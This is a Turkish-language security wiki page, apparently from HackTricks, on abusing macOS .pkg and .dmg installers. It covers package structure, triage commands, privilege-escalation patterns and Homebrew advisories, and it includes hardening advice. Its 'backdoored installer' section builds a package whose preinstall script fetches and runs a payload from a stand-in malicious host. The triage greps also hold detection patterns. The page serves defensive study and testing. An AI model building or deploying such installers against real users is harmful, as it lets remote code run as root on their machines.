# <span class="translation-source-anchor" id="macos-installers-abuse"></span>macOS Yükleyicilerinin Kötüye Kullanımı

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Pkg Temel Bilgileri

macOS **yükleyici paketi** (`.pkg` dosyası olarak da bilinir), macOS tarafından **yazılım dağıtmak** için kullanılan bir dosya biçimidir. Bu dosyalar, bir yazılımın doğru şekilde yüklenip çalışması için gereken her şeyi içeren bir **kutu gibidir** .

Paket dosyasının kendisi, hedef bilgisayara **yüklenecek dosya ve dizin hiyerarşisini** içeren bir arşivdir. Ayrıca, yapılandırma dosyalarını ayarlamak veya yazılımın eski sürümlerini temizlemek gibi yükleme öncesinde ve sonrasında görevleri gerçekleştiren **komut dosyaları** da içerebilir.

### <span class="translation-source-anchor" id="package-structure"></span>Paket Yapısı

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Dağıtım (xml)**: Özelleştirmeler (başlık, karşılama metni…) ve komut dosyası/yükleme denetimleri
- **PackageInfo (xml)**: Bilgiler, yükleme gereksinimleri, yükleme konumu, çalıştırılacak komut dosyalarının yolları
- **Malzeme listesi (bom)**: Dosya izinleriyle birlikte yüklenecek, güncellenecek veya kaldırılacak dosyaların listesi
- **Yük (CPIO arşivi, gzip ile sıkıştırılmış)**: PackageInfo içindeki `install-location` konumuna yüklenecek dosyalar
- **Komut dosyaları (CPIO arşivi, gzip ile sıkıştırılmış)**: Yürütülmek üzere geçici bir dizine çıkarılan yükleme öncesi ve sonrası komut dosyaları ve diğer kaynaklar.

### <span class="translation-source-anchor" id="decompress"></span>Sıkıştırmayı açma

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Yükleyicinin içeriğini elle açmadan görüntülemek için ücretsiz [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/) aracını da kullanabilirsiniz.

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Statik inceleme kısayolları

Amaç analiz yapmaksa, önce paketi **`Installer.app` ile açmaktan kaçının**. Bazı paketler, Installer açılır açılmaz kod çalıştırabilir (örneğin `system.run()` veya yükleyici eklentileri aracılığıyla); bu nedenle çevrimdışı çıkarma genellikle daha güvenli bir başlangıç noktasıdır.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>DMG Temel Bilgileri

DMG dosyaları veya Apple Disk Görüntüleri, Apple'ın macOS işletim sistemi tarafından disk görüntüleri için kullanılan bir dosya biçimidir. DMG dosyası, genellikle sıkıştırılmış ve bazen şifrelenmiş ham blok verileri içeren, temelde **bağlanabilir bir disk görüntüsüdür** (kendi dosya sistemini içerir). Bir DMG dosyasını açtığınızda macOS, içeriğine erişebilmeniz için onu **fiziksel bir diskmiş gibi bağlar**.

> [!CAUTION]
> Not: **`.dmg`** yükleyicileri **o kadar çok biçimi** destekler ki geçmişte güvenlik açıkları içeren bazıları **çekirdek düzeyinde kod yürütme** elde etmek için kötüye kullanılmıştır.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Disk Görüntüsü Yapısı

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

DMG dosyasının hiyerarşisi içeriğe bağlı olarak değişebilir. Ancak uygulama DMG'leri genellikle şu yapıyı izler:

- Üst Düzey: Disk görüntüsünün köküdür. Genellikle uygulamayı ve muhtemelen Applications klasörüne bir bağlantıyı içerir.
  - Uygulama (.app): Gerçek uygulamadır. macOS'te uygulama, genellikle uygulamayı oluşturan çok sayıda ayrı dosya ve klasör içeren bir pakettir.
  - Applications Bağlantısı: macOS'teki Applications klasörüne giden bir kısayoldur. Amacı, uygulamayı yüklemenizi kolaylaştırmaktır. Uygulamayı yüklemek için .app dosyasını bu kısayola sürükleyebilirsiniz.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Paket kötüye kullanımıyla yetki yükseltme

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Herkese açık dizinlerden yürütme

Bir kurulum öncesi veya sonrası betiği **`/var/tmp/Installerutil`** gibi bir dosyayı yürütüyorsa ve saldırgan bu dosyayı değiştirebiliyorsa, yükleyici dosyayı çağırdığında saldırgan yetkilerini yükseltebilir. Atıfta bulunulan konuşmalar ve adım adım anlatımlar, bu güvensiz harici betik örüntüsünün farklı biçimlerini gösteriyor.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Bu, bazı yükleyicilerin ve güncelleyicilerin **root olarak bir şey yürütmek** için çağırdığı bir [genel işlevdir](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg). Bu işlev, parametre olarak **yürütülecek** **dosyanın** **yolunu** kabul eder; ancak saldırgan bu dosyayı **değiştirebilirse** , saldırgan, root yetkisiyle yürütülmesini **kötüye kullanarak** **yetkilerini yükseltebilir**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Daha fazla bilgi için şu konuşmaya bakın: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Ortam ve shebang kötüye kullanımı

Modern PackageKit açıkları, yükleyici betiklerinin saldırganın denetimindeki bağlam hâlâ yakındayken çoğu zaman **güvenilir root kodu** olarak yürütüldüğünü gösterdi. Üretici paketlerini incelerken şunlara özellikle dikkat edin:

- `#!/bin/zsh` / `#!/bin/bash` gibi kabuk yorumlayıcıları
- `sudo -u $USER`, `launchctl asuser` gibi çağrılar veya `$USER`, `$HOME`, `PATH`, `TMPDIR` ya da göreli yollara güvenen her türlü mantık
- Kullanıcı denetimindeki başlangıç dosyalarını veya kitaplıkları yükleyebilen kabuk dışı yorumlayıcılar

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

2024 PackageKit root ortamı açığı (`~/.zshenv` / `~/.bash*` dosyalarının kullanıcı tarafından başlatılan kurulumlar sırasında devralınması) için [genel macOS yetki yükseltme sayfasına](../macos-privilege-escalation.md) bakın. Paket **Apple tarafından imzalanmışsa**, aynı betik açığı **SIP/TCC açısından önemli** hâle gelebilir; çünkü `system_installd`, `com.apple.rootless.install.heritable` taşıyor olabilir; [SIP sayfasına](../macos-security-protections/macos-sip.md) bakın.<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Durum bilgisi taşıyan girdiler ve örtük geri çağrılar

İncelemeyi yalnızca bariz komut enjeksiyonuyla sınırlamayın. Root yetkisiyle çalışan bir `preinstall`/`postinstall`, **kurulumdan önce var olan durumu** kullandığında bir güven sınırını aşabilir: `/tmp` veya `/var/tmp` içindeki tahmin edilebilir dosyalar, kullanıcının yazabildiği mevcut bir kurulum ağacı, yapılandırma dosyaları, depo meta verileri veya daha sonra `chown`'a aktarılan bir kullanıcı adı.<sup>[[9]](#references)[[10]](#references)</sup>

Yakın tarihli iki Homebrew yükleyici açığı, tekrar kullanılabilir örnekleri gösteriyor:

- **Saldırganın belirlediği sahiplik:** Bir paket kullanıcısı geçersiz kılma değeri, sahibi, modu, ACL'leri, sembolik bağlantı durumu veya kaynağı doğrulanmadan tahmin edilebilir `/var/tmp/.homebrew_pkg_user.plist` dosyasından okundu. Düşük yetkili bir kullanıcı kendi hesabını seçebiliyordu; ardından root yetkisiyle çalışan bir `postinstall`, Homebrew ağacının ve önbelleğinin sahipliğini özyinelemeli olarak bu hesaba aktarabiliyordu. Bu, kabuk enjeksiyonu değil, bir yetki atama açığıydı.<sup>[[9]](#references)</sup>
- **Mevcut bir ağaçtan gelen araç geri çağrıları:** kök yetkileriyle çalışan bir `postinstall`, normal kullanıcısı tarafından yazılabilir olması kasıtlı olarak sağlanan bir kurulumun içinde `git checkout` çalıştırdı. Bu nedenle çalıştırılabilir bir `.git/hooks/post-checkout` dosyası yerleştirmek, sonraki bir GUI/MDM paket yükseltmesinin kök yetkileriyle kod çalıştırmasına yol açtı. Intel yolunda, paketlenmiş `.git` dizininin mevcut depoyla birleştirilmesi saldırganın eklediği kancaları da korudu.<sup>[[10]](#references)</sup>

İkinci temel mekanizmanın yetkili bir test sırasında modellenmesi kolaydır; tetikleme, savunmasız ayrıcalıklı yükleyici kanca destekleyen bir Git işlemini daha sonra çalıştırdığında gerçekleşir.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

İç içe paketleri açın ve saldırgan denetimindeki her kaynağı ayrıcalıklı bir hedefle eşleştirin. Doğrudan yürütmenin yanı sıra ayrıştırıcıları, sahiplik değişikliklerini ve eklenti/kanca mekanizmaları olan araçları da arayın.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Güvenliği güçlendirmek için ayrıcalıklı girdileri kök sahipliğindeki bir hazırlama dizinine taşıyın ve kullanmadan hemen önce her yolu doğrulayın (normal dosya, beklenen sahiplik/izinler, güvensiz ACL olmaması ve sembolik bağlantıların izlenmemesi). Güvenilmeyen bir kimlikten başlayarak sahipliği özyinelemeli biçimde değiştirmekten kaçının. Git'in önceden var olan bir ağaç üzerinde çalışması gerektiğinde, geri çağrıları açıkça devre dışı bırakın (örneğin, `git -c core.hooksPath=/dev/null ...`) ya da Git'i çağırmadan önce depo üst verilerini atomik olarak değiştirin.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Bağlama yoluyla yürütme

Bir yükleyici `/tmp/fixedname/bla/bla` konumuna yazıyorsa, `/tmp/fixedname` üzerine noowners ile bir **bağlama noktası oluşturmak** mümkündür; böylece kurulum sürecini kötüye kullanmak için **kurulum sırasında herhangi bir dosyayı değiştirebilirsiniz** .

Buna örnek olarak, kök yetkileriyle kod çalıştırmak amacıyla **düzenli aralıklarla çalışan bir betiğin üzerine yazmayı** başaran **CVE-2021-26089** verilebilir. Daha fazla bilgi için şu sunuma göz atın: [**OBTS v4.0: "Mount(ain) of Bugs" - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>Kötü amaçlı yazılım olarak pkg

### <span class="translation-source-anchor" id="empty-payload"></span>Boş yük

Betiklerdeki kötü amaçlı yazılım dışında gerçek bir yük içermeyen, yalnızca **kurulum öncesi ve sonrası betikleri** bulunan bir **`.pkg`** dosyası oluşturmak mümkündür.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>Distribution XML'inde JS

Paketin **distribution XML** dosyasına **`<script>`** etiketleri eklemek mümkündür; bu kod çalıştırılır ve **`system.run`** kullanılarak **komutlar çalıştırılabilir** :

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Distribution paketlerinde bu genellikle üst düzey `Distribution` dosyasının harici betiklere izin vermesine bağlıdır; örneğin `allow-external-scripts="true"` ile. Bu nedenle yalnızca `preinstall` / `postinstall` öğelerini incelemek yeterli değildir: **Distribution XML'inin kendisi** `installation-check` / `volume-check` kancaları ve doğrudan `system.run()` / `system.runOnce()` yürütme yolları içerebilir.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Arka kapı eklenmiş yükleyici

dist.xml içinde betik ve JS kodu kullanan kötü amaçlı yükleyici

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [DEF CON 27 - Paketleri Açmak: macOS Yükleyici Paketlerinin İçine Bir Bakış ve Yaygın Güvenlik Açıkları](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: "macOS Yükleyicilerinin Vahşi Dünyası" - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Paketleri Açmak: macOS Yükleyici Paketlerinin İçine Bir Bakış](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS Red Teaming: Kurulum Paketlerinden Yararlanma](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: macOS PackageKit Ayrıcalık Yükseltmesi](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Apple İmzalı Paketlerle SIP'yi Aşmak](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: "Hata Dağı" - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - macOS'ta 1000 Kurulum Paketiyle Ölüm ve Her Şeyin Bozuk Olması!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Homebrew macOS yükleyicisi, kullanıcı tarafından denetlenen bir package-user plist dosyasına güveniyor](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [macOS PKG postinstall içindeki Git hook'ları üzerinden kök düzeyinde kod yürütme](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
